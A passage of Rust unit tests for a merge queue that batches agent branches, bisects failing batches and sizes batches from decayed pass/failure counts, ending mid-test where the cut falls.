    fn candidate_note(f: &crate::testfx::Fx, sha: &str, status: &str, run: u64, jobs: serde_json::Value) {
        let n: crate::base::CiNote = serde_json::from_value(serde_json::json!({
            "status": status, "run": run, "sha": sha, "ref": "refs/heads/agent/x", "started": "2999-01-01T00:00:00Z",
            "log": format!("mf ci log {run}"), "jobs": jobs,
        }))
        .unwrap();
        f.forge.write_ci_note(&f.bare, &n).unwrap();
    }

    #[test]
    fn a_batch_whose_run_started_takes_no_new_branch_even_one_queued_first() {
        // mf-olrp: a branch queued while a batch's run goes waits for the next batch instead of
        // starting a second run beside the first, --first included.
        let f = fx();
        for b in ["agent/a", "agent/b"] {
            f.commit(b, Some("main"), b.trim_start_matches("agent/"));
            f.queue(b);
        }
        step(&f.forge).unwrap();
        let b_cand = f.entry("agent/b").sha.unwrap();
        assert_eq!(f.spooled(&b_cand), 1, "the batch's run is asked for");
        f.commit("agent/c", Some("main"), "c");
        f.queue("agent/c");
        step(&f.forge).unwrap();
        let c = f.entry("agent/c");
        assert_eq!((c.state.as_str(), c.why.as_str()), ("queued", "waiting for the next batch: the one ahead of it is under test"), "{c:?}");
        assert_eq!(f.entry("agent/b").sha.unwrap(), b_cand, "the running batch is left as it is");
        f.commit("agent/d", Some("main"), "d");
        f.queue("agent/d");
        first(&f.forge, &f.owner, "r", &["agent/d".to_string()]).unwrap();
        step(&f.forge).unwrap();
        let d = f.entry("agent/d");
        assert_eq!((d.state.as_str(), d.why.as_str()), ("queued", "waiting for the next batch: the one ahead of it is under test"), "--first waits too: {d:?}");
        assert_eq!(f.entry("agent/b").sha.unwrap(), b_cand, "still the running batch");
    }

    #[test]
    fn a_first_branch_left_behind_a_merged_batch_leads_the_next_with_everything_waiting() {
        // mf-olrp (wicket run 10775): wk-u7u50-3 was queued --first while a batch ran, joined its
        // stack, and after that batch merged its leftover candidate in flight got a run to itself
        // while 12 branches waited. Now it waits, then leads the next batch with all of them.
        let f = fx();
        for b in ["agent/a", "agent/b"] {
            f.commit(b, Some("main"), b.trim_start_matches("agent/"));
            f.queue(b);
        }
        step(&f.forge).unwrap();
        let b_cand = f.entry("agent/b").sha.unwrap();
        f.note(&b_cand, "running", 7, &chrono::Utc::now().to_rfc3339());
        for c in ["agent/c", "agent/d", "agent/e"] {
            f.commit(c, Some("main"), c.trim_start_matches("agent/"));
            f.queue(c);
        }
        first(&f.forge, &f.owner, "r", &["agent/c".to_string()]).unwrap();
        for _ in 0..3 {
            step(&f.forge).unwrap();
            for c in ["agent/c", "agent/d", "agent/e"] {
                let e = f.entry(c);
                assert_eq!(e.state, "queued", "{c} waits for the running batch: {e:?}");
            }
            assert_eq!(f.spooled(&b_cand), 1, "only the running batch's run");
        }
        // The run ahead merges: c leads the next batch, with d and e together, not alone.
        f.note(&b_cand, "pass", 8, &chrono::Utc::now().to_rfc3339());
        step(&f.forge).unwrap();
        assert_eq!((f.entry("agent/a").state.as_str(), f.entry("agent/b").state.as_str()), ("merged", "merged"));
        let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
        let (c, d, e) = (f.entry("agent/c"), f.entry("agent/d"), f.entry("agent/e"));
        assert_eq!((c.state.as_str(), c.base.as_deref()), ("rebased", Some(main.as_str())), "c leads the next batch: {c:?}");
        assert_eq!((d.state.as_str(), d.base.as_deref()), ("rebased", c.sha.as_deref()), "d joins it: {d:?}");
        assert_eq!((e.state.as_str(), e.base.as_deref()), ("rebased", d.sha.as_deref()), "e joins it: {e:?}");
        let e_cand = e.sha.unwrap();
        assert_eq!(f.spooled(&e_cand), 1, "the next batch runs once, at its top");
        assert_eq!(f.spooled(c.sha.as_deref().unwrap()), 0, "c is not left with a lone run");
    }

    #[test]
    fn a_run_below_that_fails_while_the_top_runs_starts_no_search() {
        // mf-49m: the top run decides; a lower run's failure starts no bisection while the top's
        // run still goes. Its pass would still merge (step 2).
        let f = fx();
        for b in ["agent/a", "agent/b", "agent/c"] {
            f.commit(b, Some("main"), b.trim_start_matches("agent/"));
            f.queue(b);
        }
        step(&f.forge).unwrap();
        let (a, b, c) = (f.entry("agent/a").sha.unwrap(), f.entry("agent/b").sha.unwrap(), f.entry("agent/c").sha.unwrap());
        let job = |s: &str| serde_json::json!([{ "job": "ci/test", "runs_on": "rust", "status": s }]);
        candidate_note(&f, &b, "fail", 7, job("fail"));
        candidate_note(&f, &c, "running", 8, job("running"));
        step(&f.forge).unwrap();
        assert_eq!(f.spooled(&a), 0, "no search starts while the top's run goes");
        assert!(["agent/a", "agent/b", "agent/c"].iter().all(|x| f.entry(x).state == "rebased"), "nothing dropped yet");
        candidate_note(&f, &c, "fail", 8, job("fail"));
        step(&f.forge).unwrap();
        assert_eq!(f.spooled(&a), 1, "the top's failure starts the search");
    }

    #[test]
    fn a_run_below_that_passes_merges_its_entries_while_the_top_still_runs() {
        // mf-49m (Alex 2026-12-13): stacked runs, the top decides a failure, but a lower run that
        // passes merges what it tested at once; the top goes on testing the rest.
        let f = fx();
        for b in ["agent/a", "agent/b", "agent/c"] {
            f.commit(b, Some("main"), b.trim_start_matches("agent/"));
            f.queue(b);
        }
        step(&f.forge).unwrap();
        let (b, c) = (f.entry("agent/b").sha.unwrap(), f.entry("agent/c").sha.unwrap());
        let job = |s: &str| serde_json::json!([{ "job": "ci/test", "runs_on": "rust", "status": s }]);
        candidate_note(&f, &b, "pass", 7, job("pass"));
        candidate_note(&f, &c, "running", 8, job("running"));
        step(&f.forge).unwrap();
        assert_eq!((f.entry("agent/a").state.as_str(), f.entry("agent/b").state.as_str()), ("merged", "merged"), "the lower run's pass merges its entries");
        let c = f.entry("agent/c");
        assert!(c.open(), "the top's entry stays while its run goes: {c:?}");
    }

    #[test]
    fn a_batch_waits_its_linger_for_more_branches_and_first_skips_it() {
        // mf-49m: with batch_linger_s set, a new batch's run waits that long after its newest
        // branch joined; --first doesn't wait.
        let f = fx();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "batch_linger_s = 300\n");
        f.commit("agent/a", Some("main"), "a");
        f.queue("agent/a");
        step(&f.forge).unwrap();
        let a = f.entry("agent/a");
        assert_eq!(f.spooled(a.sha.as_deref().unwrap()), 0, "it waits");
        assert!(a.why.contains("starts in") && a.why.contains("join"), "{}", a.why);
        first(&f.forge, &f.owner, "r", &["agent/a".to_string()]).ok();
        f.commit("agent/z", Some("main"), "z");
        f.queue("agent/z");
        first(&f.forge, &f.owner, "r", &["agent/z".to_string()]).unwrap();
        step(&f.forge).unwrap();
        let asked: i64 = load(&f.forge).unwrap().iter().filter(|e| e.state == "rebased").map(|e| f.spooled(e.sha.as_deref().unwrap())).sum();
        assert_eq!(asked, 1, "a batch with a --first branch starts at once");
    }

    #[test]
    fn a_branch_joins_the_queue_only_once_its_own_ci_passed_unless_forced() {
        // Alex 2026-12-12: branches whose own CI hadn't run or had failed joined batches, so a batch
        // failed on one branch's own fault and the queue bisected for it.
        let f = fx();
        let job = |s: &str| serde_json::json!([{ "job": "ci/test", "runs_on": "rust", "status": s }]);
        let try_add = |b: &str, force: bool| add(&f.forge, &f.owner, "r", &[b.to_string()], force);
        let none = f.commit("agent/none", Some("main"), "n");
        let err = try_add("agent/none", false).unwrap_err().to_string();
        assert!(err.contains("own CI hasn't run on") && err.contains(&none[..12]), "{err}");
        let running = f.commit("agent/running", Some("main"), "r");
        candidate_note(&f, &running, "running", 11, job("running"));
        let err = try_add("agent/running", false).unwrap_err().to_string();
        assert!(err.contains("still running") && err.contains("run 11") && err.contains("mf ci wait agent/running"), "{err}");
        let failed = f.commit("agent/failed", Some("main"), "f");
        candidate_note(&f, &failed, "fail", 12, job("fail"));
        let err = try_add("agent/failed", false).unwrap_err().to_string();
        assert!(err.contains("own CI failed") && err.contains("run 12: ci/test"), "{err}");
        assert!(load(&f.forge).unwrap().iter().all(|e| !e.open()), "nothing refused was queued");
        let passed = f.commit("agent/passed", Some("main"), "p");
        candidate_note(&f, &passed, "pass", 13, job("pass"));
        assert_eq!(try_add("agent/passed", false).unwrap().len(), 1, "a branch whose own CI passed joins");
        assert_eq!(try_add("agent/failed", true).unwrap().len(), 1, "--force queues it anyway");
    }

    #[test]
    fn batch_size_math_uses_the_prior_decay_and_bounds() {
        let s = crate::repoconf::MergeQueueSettings::default();
        assert_eq!(batch_size_for(20.0, 2.0, &s), 7, "ln(0.5)/ln(0.9) rounds to 7");
        assert_eq!(batch_size_for(20.0, 0.0, &s), 32, "no bad: the maximum");
        assert_eq!(batch_size_for(20.0, 1e-15, &s), 32, "bad ~ 0: the maximum");
        assert_eq!(batch_size_for(10.0, 10.0, &s), 1, "p=0 clamps to min_batch");
        let bounds = crate::repoconf::MergeQueueSettings { pass_chance: 0.5, remember: 10, min_batch: 3, max_batch: 5 };
        assert_eq!(batch_size_for(100.0, 0.0, &bounds), 5, "clamped to max_batch");
        assert_eq!(batch_size_for(100.0, 0.1, &bounds), 5, "clamped to max_batch even with some bad");
        assert_eq!(batch_size_for(10.0, 9.5, &bounds), 3, "clamped to min_batch");
    }

    #[test]
    fn a_new_repo_starts_at_20_seen_2_bad_and_decays_each_verdict() {
        // mf-olrp: seen = seen*29/30 + 1; bad = bad*29/30 + (1 if own failure); a new repo is
        // seen 20, bad 2; a batch's size is frozen in current while verdicts set the next size.
        let f = fx();
        for b in ["agent/a", "agent/b"] {
            f.commit(b, Some("main"), b.trim_start_matches("agent/"));
            f.queue(b);
        }
        step(&f.forge).unwrap();
        let s = load_batch_size(&f.forge, "r").unwrap();
        assert_eq!((s.size, s.current), (7, Some(7)), "no fixed minimum of 8: {s:?}");
        close(s.seen, 20.0);
        close(s.bad, 2.0);
        let top = f.entry("agent/b").sha.unwrap();
        f.note(&top, "pass", 1, "2999-01-01T00:00:00Z");
        step(&f.forge).unwrap();
        for b in ["agent/a", "agent/b"] {
            assert_eq!(f.entry(b).state, "merged");
        }
        let d = 29.0 / 30.0;
        let mut seen = 20.0;
        let mut bad = 2.0;
        for _ in 0..2 {
            seen = seen * d + 1.0;
            bad *= d;
        }
        let s = load_batch_size(&f.forge, "r").unwrap();
        close(s.seen, seen);
        close(s.bad, bad);
        assert_eq!((s.current, s.size), (None, batch_size_for(seen, bad, &crate::repoconf::MergeQueueSettings::default())), "{s:?}");
        assert_eq!(s.size, 7, "two passes still round to 7");
        assert_eq!(batch_size(&f.forge, "r"), 7);
    }

    #[test]
    fn an_own_failure_decays_and_adds_bad_and_is_taken_back_if_the_same_head_passes() {
        let f = fx();
        let repo = f.forge.repo("r").unwrap();
        let settings = crate::repoconf::MergeQueueSettings::default();
        let mut b = load_batch_size_for(&f.forge, "r", &repo, &settings).unwrap();
        close(b.seen, 20.0);
        close(b.bad, 2.0);
        let d = 29.0 / 30.0;
        apply_verdict(&f.forge, "r", &mut b, &settings, false, Some("head1")).unwrap();
        close(b.seen, 20.0 * d + 1.0);
        close(b.bad, 2.0 * d + 1.0);
        // The same commit passing later takes the drop's decayed weight back from both.
        apply_verdict(&f.forge, "r", &mut b, &settings, true, Some("head1")).unwrap();
        close(b.seen, (20.0 * d + 1.0) * d + 1.0 - d);
        close(b.bad, (2.0 * d + 1.0) * d - d);
        assert!(b.bad > 0.0 && b.bad < 3.0);
        // A different head's merge does not take it back.
        apply_verdict(&f.forge, "r", &mut b, &settings, false, Some("head2")).unwrap();
        let before = b.bad;
        apply_verdict(&f.forge, "r", &mut b, &settings, true, Some("head3")).unwrap();
        close(b.bad, before * d);
    }

    #[test]
    fn conflicts_owned_and_infrastructure_failures_change_neither_seen_nor_bad() {
        // mf-olrp/mf-aeh8: only an own failure (drop_failed_front) or a merge counts.
        let f = fx();
        f.commit_file("agent/mf-71-x", Some("main"), "c.txt", "mine");
        f.commit_file("main", Some("main"), "c.txt", "main's");
        let names = ["agent/mf-72-a", "agent/mf-73-b"];
        for b in names {
            f.commit(b, Some("main"), b.rsplit('-').next().unwrap());
        }
        f.main_green();
        f.queue("agent/mf-71-x");
        for b in names {
            f.queue(b);
        }
        step(&f.forge).unwrap();
        assert_eq!(f.entry("agent/mf-71-x").state, "dropped", "{:?}", f.entry("agent/mf-71-x"));
        assert!(f.entry("agent/mf-71-x").why.contains("conflicts with main"), "{}", f.entry("agent/mf-71-x").why);
        let s = load_batch_size(&f.forge, "r").unwrap();
        assert_eq!((s.size, s.current), (7, Some(7)), "{s:?}");
        close(s.seen, 20.0);
        close(s.bad, 2.0);
        // One queued behind the running batch, then owned by its author: dropped, not counted.
        f.commit("agent/mf-74-y", Some("main"), "y");
        f.queue("agent/mf-74-y");
        step(&f.forge).unwrap();
        own(&f.forge, &f.owner, "r", "agent/mf-74-y", "mine, not the batch's").unwrap();
        assert_eq!(f.entry("agent/mf-74-y").state, "dropped");
        let s = load_batch_size(&f.forge, "r").unwrap();
        close(s.seen, 20.0);
        close(s.bad, 2.0);
        // The two merges count: two decays, two seen increments, no bad additions.
        let top = f.entry(names[1]).sha.unwrap();
        f.note_on(&top, "refs/heads/agent/mf-73-b", "pass", 5, "2999-01-01T00:00:00Z");
        step(&f.forge).unwrap();
        for b in names {
            assert_eq!(f.entry(b).state, "merged", "{:?}", f.entry(b));
        }
        let d = 29.0 / 30.0;
        let (seen, bad) = (20.0 * d * d + d + 1.0, 2.0 * d * d);
        let s = load_batch_size(&f.forge, "r").unwrap();
        close(s.seen, seen);
        close(s.bad, bad);
        assert_eq!((s.current, s.size), (None, batch_size_for(seen, bad, &crate::repoconf::MergeQueueSettings::default())), "{s:?}");
    }

    #[test]
    fn an_infrastructure_failure_changes_neither_seen_nor_bad() {
        let f = fx();
        let head = f.commit("agent/b", Some("main"), "b");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        assert_eq!(f.spooled(&head), 1, "its candidate is tested");
        failed_note(&f, &head, 1, "2999-01-01T00:00:00Z", serde_json::json!([job("error", "starting the job's box: gateway spawn timed out", true)]));
        step(&f.forge).unwrap();
        assert_eq!(f.entry("agent/b").state, "rebased", "infrastructure never drops it");
        let s = load_batch_size(&f.forge, "r").unwrap();
        close(s.seen, 20.0);
        close(s.bad, 2.0);
        assert_eq!(s.size, 7, "{s:?}");
    }

    #[test]
    fn a_batch_whose_failure_its_author_owns_does_not_count_but_the_rest_merging_does() {
        // mf-olrp: its top's run failed, the author owned it before any search, and the rest merged
        // without it. The owned drop changes neither; only the remaining branch's merge counts.
        let f = fx();
        let names = ["agent/mf-75-a", "agent/mf-76-b"];
        for b in names {
            f.commit(b, Some("main"), b.rsplit('-').next().unwrap());
            f.queue(b);
        }
        f.main_green();
        step(&f.forge).unwrap();
        let top = f.entry(names[1]).sha.unwrap();
        a_failed_note(&f, &top, "refs/heads/agent/mf-76-b", 61, "step 3 (tests) failed: exit 101");
        step(&f.forge).unwrap();
        own(&f.forge, &f.owner, "r", names[1], "my test broke it").unwrap();
        for _ in 0..3 {
            step(&f.forge).unwrap();
        }
        let a = f.entry(names[0]).sha.unwrap();
        f.note_on(&a, "refs/heads/agent/mf-75-a", "pass", 62, "2999-01-02T00:00:00Z");
        for _ in 0..2 {
            step(&f.forge).unwrap();
        }
        assert_eq!(f.entry(names[0]).state, "merged", "{:?}", f.entry(names[0]));
        let d = 29.0 / 30.0;
        let (seen, bad) = (20.0 * d + 1.0, 2.0 * d);
        let s = load_batch_size(&f.forge, "r").unwrap();
        close(s.seen, seen);
        close(s.bad, bad);
        assert_eq!(s.size, batch_size_for(seen, bad, &crate::repoconf::MergeQueueSettings::default()), "not halved: {s:?}");
    }

    #[test]
    fn merge_queue_settings_are_read_from_main_not_a_branch() {
        let f = fx();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "[merge_queue]\npass_chance = 0.8\nremember = 20\nmin_batch = 2\nmax_batch = 10\n");
        f.commit_file("agent/x", Some("main"), crate::repoconf::PATH, "[merge_queue]\npass_chance = 0.2\nremember = 5\nmin_batch = 1\nmax_batch = 3\n");
        let stats = queue_stats(&f.forge, "r");
        assert_eq!(
            stats.settings,
            crate::repoconf::MergeQueueSettings { pass_chance: 0.8, remember: 20, min_batch: 2, max_batch: 10 },
            "main's [merge_queue] is in force, not the branch's"
        );
    }

    #[test]
    fn reading_batch_stats_does_not_write_the_row() {
        let f = fx();
        let _ = queue_stats(&f.forge, "r");
        let _ = batch_size(&f.forge, "r");
        let c = db(&f.forge).unwrap();
        let count = |c: &rusqlite::Connection| c.query_row("SELECT COUNT(*) FROM queue_batch_size WHERE repo = 'r'", [], |r| r.get::<_, i64>(0)).unwrap();
        assert_eq!(count(&c), 0, "a read does not seed or create the row");
        // A stale pre-olrp row is shown as it would compute, but left untouched by a read.
        c.execute("INSERT INTO queue_batch_size (repo, size, current, failed) VALUES ('r', 2, NULL, 0)", []).unwrap();
        let stats = queue_stats(&f.forge, "r");
        assert_eq!(stats.n, 7, "the read computes the size");
        let row: (i64, Option<f64>, Option<f64>, Option<i64>) = c
            .query_row("SELECT size, seen, bad, seeded FROM queue_batch_size WHERE repo = 'r'", [], |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?, r.get(3)?)))
            .unwrap();
        assert_eq!(row, (2, None, None, None), "the row is unchanged by the read");
        // A seeded row's stale size is recomputed for display only, not saved by the read.
        c.execute("UPDATE queue_batch_size SET seen = 20, bad = 2, seeded = 1 WHERE repo = 'r'", []).unwrap();
        assert_eq!(queue_stats(&f.forge, "r").n, 7);
        let size: i64 = c.query_row("SELECT size FROM queue_batch_size WHERE repo = 'r'", [], |r| r.get(0)).unwrap();
        assert_eq!(size, 2, "still unchanged");
    }

    #[test]
    fn tiny_drop_weights_are_deleted() {
        let f = fx();
        let repo = f.forge.repo("r").unwrap();
        let settings = crate::repoconf::MergeQueueSettings::default();
        let mut b = load_batch_size_for(&f.forge, "r", &repo, &settings).unwrap();
        let c = db(&f.forge).unwrap();
        c.execute("INSERT INTO queue_drop_weight (repo, head, weight) VALUES ('r', 'old', 0.005)", []).unwrap();
        apply_verdict(&f.forge, "r", &mut b, &settings, true, Some("other")).unwrap();
        let n: i64 = c.query_row("SELECT COUNT(*) FROM queue_drop_weight WHERE repo = 'r' AND head = 'old'", [], |r| r.get(0)).unwrap();
        assert_eq!(n, 0, "a weight that decays below 0.01 is removed by the step");
    }

    #[test]
    fn seeding_takes_back_a_rebuilt_branch_drop_when_it_merges() {
        // mf-olrp review: drop sha is the branch head, merge sha is the merged candidate. New
        // merge audit lines carry the branch head in `head`; older ones only let us match the
        // drop's candidate against the merged candidate. Both take the rebuild back.
        let d = 29.0 / 30.0;
        let (seen, bad) = (20.0 * d * d + 1.0, 2.0 * d * d);
        for with_head in [true, false] {
            let f = fx();
            let repo = f.forge.repo("r").unwrap();
            let head = "1111111111111111111111111111111111111111";
            let cand = "2222222222222222222222222222222222222222";
            crate::audit::append(
                &repo,
                &f.owner,
                "merge_queue_drop",
                serde_json::json!({
                    "ref": "refs/heads/agent/x", "sha": head, "candidate": cand,
                    "why": "CI didn't pass for its candidate 222222222222, run 2"
                }),
            )
            .unwrap();
            let mut merge = serde_json::json!({ "ref": "refs/heads/agent/x", "sha": cand });
            if with_head {
                merge["head"] = serde_json::json!(head);
            }
            crate::audit::append(&repo, &f.owner, "merge", merge).unwrap();
            let s = load_batch_size(&f.forge, "r").unwrap();
            close(s.seen, seen);
            close(s.bad, bad);
        }
    }

    #[test]
    fn live_take_back_matches_a_rebuilt_branch_by_its_head() {
        let f = fx();
        f.commit("agent/x", Some("main"), "x1");
        let head = f.commit("agent/x", None, "x2");
        f.main_green();
        f.queue("agent/x");
        step(&f.forge).unwrap();
        let e = f.entry("agent/x");
        let cand = e.sha.unwrap();
        assert_ne!(cand, head, "rebuilt branch: candidate is a squash");
        assert_eq!(e.head.as_deref(), Some(head.as_str()));
        f.note(&cand, "fail", 10, "2999-01-01T00:00:00Z");
        step(&f.forge).unwrap();
        assert_eq!(f.entry("agent/x").state, "dropped");
        let c = db(&f.forge).unwrap();
        let keyed: String = c.query_row("SELECT head FROM queue_drop_weight WHERE repo = 'r'", [], |r| r.get(0)).unwrap();
        assert_eq!(keyed, head, "the live drop is keyed by branch head");
        let d = 29.0 / 30.0;
        let s = load_batch_size(&f.forge, "r").unwrap();
        close(s.seen, 20.0 * d + 1.0);
        close(s.bad, 2.0 * d + 1.0);
        // Queue the same head again; its pass and merge take the drop back.
        add(&f.forge, &f.owner, "r", &["agent/x".to_string()], true).unwrap();
        step(&f.forge).unwrap();
        let e = f.entry("agent/x");
        let cand2 = e.sha.unwrap();
        assert_ne!(cand2, head);
        f.note(&cand2, "pass", 11, "2999-01-01T00:00:00Z");
        step(&f.forge).unwrap();
        assert_eq!(f.entry("agent/x").state, "merged");
        let s = load_batch_size(&f.forge, "r").unwrap();
        close(s.seen, 20.0 * d * d + 1.0);
        close(s.bad, 2.0 * d * d);
        let left: i64 = c.query_row("SELECT COUNT(*) FROM queue_drop_weight WHERE repo = 'r' AND head = ?1", [&head], |r| r.get(0)).unwrap();
        assert_eq!(left, 0, "taken back");
        let audit = f.forge.audit_show("r").unwrap();
        let merge = audit["lines"].as_array().unwrap().iter().rev().find(|l| l["event"] == "merge").unwrap().clone();
        assert_eq!(merge["head"].as_str(), Some(head.as_str()), "the merge audit names the branch head: {merge}");
        assert_eq!(merge["sha"].as_str(), Some(cand2.as_str()), "and the merged candidate");
    }

    #[test]
    fn an_existing_repo_seeds_seen_and_bad_from_its_audit_log_once() {
        // mf-olrp: prior (20 seen, 2 bad) replayed over merges and own-failure drops from the
        // repo's audit log; other drops (conflict/owned/infra) don't count. A deploy's old row
        // (size=2, no seen/bad) is reseeded instead of staying at 2.
        let f = fx();
        let repo = f.forge.repo("r").unwrap();
        let d = 29.0 / 30.0;
        for event in ["merge", "merge"] {
            crate::audit::append(&repo, &f.owner, event, serde_json::json!({ "ref": "refs/heads/agent/a", "sha": "aaaa" })).unwrap();
        }
        crate::audit::append(&repo, &f.owner, "merge_queue_drop", serde_json::json!({ "ref": "refs/heads/agent/b", "sha": "bbbb", "why": "CI didn't pass for its candidate bbbb, run 2" })).unwrap();
        crate::audit::append(&repo, &f.owner, "merge_queue_drop", serde_json::json!({ "ref": "refs/heads/agent/c", "sha": "cccc", "why": "its box died after its job started on 4 runs, so it is read as its own failure: CI didn't pass" })).unwrap();
        crate::audit::append(&repo, &f.owner, "merge_queue_drop", serde_json::json!({ "ref": "refs/heads/agent/e", "sha": "eeee", "why": "conflicts with main: x.txt" })).unwrap();
        crate::audit::append(&repo, &f.owner, "merge_queue_drop", serde_json::json!({ "ref": "refs/heads/agent/g", "sha": "gggg", "why": "its author owned the batch's failure: mine" })).unwrap();
        // Simulate a pre-olrp row: old size 2, no seen/bad.
        let c = db(&f.forge).unwrap();
        c.execute("INSERT INTO queue_batch_size (repo, size, current, failed) VALUES ('r', 2, NULL, 0)", []).unwrap();
        let mut seen = 20.0;
        let mut bad = 2.0;
        for own in [false, false, true, true] {
            seen = seen * d + 1.0;
            bad = bad * d + if own { 1.0 } else { 0.0 };
        }
        let s = load_batch_size(&f.forge, "r").unwrap();
        close(s.seen, seen);
        close(s.bad, bad);
        assert_eq!(s.size, batch_size_for(seen, bad, &crate::repoconf::MergeQueueSettings::default()));
        assert_ne!(s.size, 2, "wicket's old size 2 is reseeded, not kept");
        // Only once: further audit lines after seeding aren't replayed on every load.
        crate::audit::append(&repo, &f.owner, "merge", serde_json::json!({ "ref": "refs/heads/agent/z", "sha": "zzzz" })).unwrap();
        let again = load_batch_size(&f.forge, "r").unwrap();
        close(again.seen, seen);
        close(again.bad, bad);
    }

    #[test]
    fn a_fresh_repo_with_no_audit_starts_at_20_seen_2_bad() {
        let f = fx();
        let s = load_batch_size(&f.forge, "r").unwrap();
        assert_eq!((s.size, s.current), (7, None), "{s:?}");
        close(s.seen, 20.0);
        close(s.bad, 2.0);
    }

    #[test]
    fn the_queues_answer_carries_the_batch_its_bisection_and_the_next_batch() {
        // mf-jvr (Alex, 2026-12-12): the page couldn't show which branches are tested together,
        // their candidate's commit and run, each job's state and time, what a failed batch is
        // bisecting, or what waits for the next batch.
        let f = fx();
        for b in ["agent/a", "agent/b", "agent/c"] {
            f.commit(b, Some("main"), b.trim_start_matches("agent/"));
            f.queue(b);
        }
        step(&f.forge).unwrap();
        let (a, b, c) = (f.entry("agent/a"), f.entry("agent/b"), f.entry("agent/c"));
        let (ca, cb, cc) = (a.sha.unwrap(), b.sha.unwrap(), c.sha.unwrap());
        // a's candidate passed, c's failed and b's is untested: the bisection tests b's candidate,
        // the lower half of a..c, and b is suspected.
        candidate_note(&f, &ca, "pass", 7, serde_json::json!([{ "job": "ci/test", "runs_on": "rust", "status": "pass", "summary": "exit 0", "waited_s": 574, "ran_s": 71, "duration_s": 645 }]));
        candidate_note(&f, &cc, "fail", 8, serde_json::json!([{ "job": "ci/test", "runs_on": "rust", "status": "fail", "summary": "exit 101" }]));
        // A branch queued after the step has no candidate yet: it waits for the next batch.
        f.commit("agent/d", Some("main"), "d");
        f.queue("agent/d");
        let q = f.forge.queue(Some("r")).unwrap();
        let row = |r: &str| q.as_array().unwrap().iter().find(|b| b["ref"] == format!("refs/heads/{r}")).cloned().unwrap_or_else(|| panic!("no row for {r}"));
        assert!(!row("agent/a")["batch"].is_null(), "the queue's answer carries the batch under test: {}", row("agent/a"));
        let block = row("agent/a")["batch"].clone();
        assert_eq!(block["batch_size"], 7, "the batch view carries the repo's batch size (mf-olrp): {block}");
        let row_a = row("agent/a");
        assert_eq!((row_a["n"].as_u64(), row_a["seen"].as_f64(), row_a["bad"].as_f64()), (Some(7), Some(20.0), Some(2.0)), "the repo's stats are in mf queue --json: {row_a}");
        close(row_a["p"].as_f64().unwrap(), 0.9);
        let settings = &row_a["merge_queue_settings"];
        assert_eq!((settings["pass_chance"].as_f64(), settings["remember"].as_u64(), settings["min_batch"].as_u64(), settings["max_batch"].as_u64()), (Some(0.5), Some(30), Some(1), Some(32)), "{settings}");
        let br = block["batch"].as_array().unwrap();
        assert_eq!(br.iter().map(|e| e["place"].as_u64().unwrap()).collect::<Vec<_>>(), [1, 2, 3], "{block}");
        assert_eq!(br.iter().map(|e| e["ref"].as_str().unwrap()).collect::<Vec<_>>(), ["refs/heads/agent/a", "refs/heads/agent/b", "refs/heads/agent/c"], "its branches in order: {block}");
        assert_eq!(br.iter().map(|e| e["candidate"].as_str().unwrap()).collect::<Vec<_>>(), [ca.as_str(), cb.as_str(), cc.as_str()], "their candidates: {block}");
        // Each job's state and time, waiting and running apart (mf-og6).
        assert_eq!(br[0]["state"], "passed", "{block}");
        let job = &br[0]["jobs"][0];
        assert_eq!((job["job"].as_str(), job["state"].as_str()), (Some("ci/test"), Some("passed")), "{block}");
        assert_eq!((job["waited_s"].as_u64(), job["ran_s"].as_u64()), (Some(574), Some(71)), "{block}");
        assert_eq!(br[2]["state"], "failed", "{block}");
        // The bisection: which half is tested and which branch is suspected.
        assert_eq!((block["testing"]["ref"].as_str(), block["testing"]["half"].as_str(), block["testing"]["state"].as_str()), (Some("refs/heads/agent/b"), Some("lower"), Some("testing")), "{block}");
        assert_eq!((block["bisect"]["from"]["ref"].as_str(), block["bisect"]["from"]["place"].as_u64()), (Some("refs/heads/agent/a"), Some(1)), "{block}");
        assert_eq!((block["bisect"]["to"]["ref"].as_str(), block["bisect"]["to"]["place"].as_u64()), (Some("refs/heads/agent/c"), Some(3)), "{block}");
        assert_eq!((block["suspect"]["ref"].as_str(), block["suspect"]["place"].as_u64()), (Some("refs/heads/agent/b"), Some(2)), "{block}");
        // What waits for the next batch, in order; every queued row carries its repo's block.
        assert_eq!(block["next"], serde_json::json!([{ "place": 4, "ref": "refs/heads/agent/d" }]), "{block}");
        assert_eq!(row("agent/d")["batch"]["next"], block["next"], "the queued branch's row has the block");
        assert_eq!(row("agent/d")["merge_queue"]["state"], "queued", "its own state, waiting its turn");
    }

    #[test]
    fn a_branch_in_the_batch_says_its_own_state_not_that_it_waits_on_the_batch_above() {
        // Alex, 2026-12-12: places 1-7 said "waits for the test of the batch above it" (place 1
        // too) while place 8 said it was testing. Each branch says only its own state now.
        let f = fx();
        for b in ["agent/a", "agent/b", "agent/c", "agent/d"] {
            f.commit(b, Some("main"), b.trim_start_matches("agent/"));
            f.queue(b);
        }
        step(&f.forge).unwrap();
        let q = f.forge.queue(Some("r")).unwrap();
        for row in q.as_array().unwrap().iter().filter(|b| !b["merge_queue"].is_null()) {
            let why = row["merge_queue"]["why"].as_str().unwrap();
            assert!(!why.contains("above it"), "{} says {why}", row["ref"]);
        }
        let at = |place: u64| q.as_array().unwrap().iter().find(|b| b["merge_queue"]["place"] == place).cloned().unwrap();
        assert_eq!(at(1)["merge_queue"]["why"].as_str(), Some("in the run of 4 branches under test"), "{}", at(1));
        assert!(at(4)["merge_queue"]["why"].as_str().unwrap().starts_with("the run of 4 branches"), "the batch's own test is the top's: {}", at(4));
        for row in q.as_array().unwrap().iter().filter(|b| !b["merge_queue"].is_null()) {
            let why = row["merge_queue"]["why"].as_str().unwrap();
            let hash = why.split_whitespace().any(|w| w.len() >= 12 && w.chars().all(|c| c.is_ascii_hexdigit()));
            assert!(!why.contains("candidate") && !hash, "words, not commits: {why}");
        }
    }

    #[test]
    fn first_goes_behind_the_entry_in_ci_and_ahead_of_the_rest() {
        let d = tempfile::tempdir().unwrap();
        let root = crate::config::Root::new(d.path());
        root.ensure().unwrap();
        let forge = Forge::new(root);
        let owner = Principal { user: "alex".into(), role: crate::config::Role::Owner, agent: None, repos: None, read_repos: None, expires: None, read_only: false, push: None, no_merge: false };
        forge.repo_create(&owner, "r").unwrap();
        let c = db(&forge).unwrap();
        for (b, state) in [("a", "rebased"), ("b", "queued"), ("c", "queued"), ("d", "merged")] {
